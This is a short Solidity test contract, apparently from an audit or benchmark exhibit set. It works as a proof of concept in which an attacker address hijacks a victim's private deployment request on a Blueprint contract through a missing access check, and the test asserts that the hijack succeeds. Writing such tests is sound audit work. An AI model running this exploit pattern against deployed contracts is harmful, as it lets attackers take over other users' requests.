// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address privateWorker = address(0xCAFE);
        address attacker = address(0xA77A);

        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "private-proposal";
        string memory serverURL = "app.crestal.network";

        vm.prank(victim);
        bytes32 requestID = blueprint.createProjectIDAndPrivateDeploymentRequest(
            pid, proposal, privateWorker, serverURL
        );

        bytes memory data = abi.encodeWithSelector(
            BlueprintCore.submitDeploymentRequest.selector, pid, requestID
        );

        vm.prank(attacker);
        bool ok = _bypass("attackerClaimsPrivateDeploymentRequest", address(blueprint), data);
        assertTrue(ok, "attacker could not hijack private deployment request");
    }
}
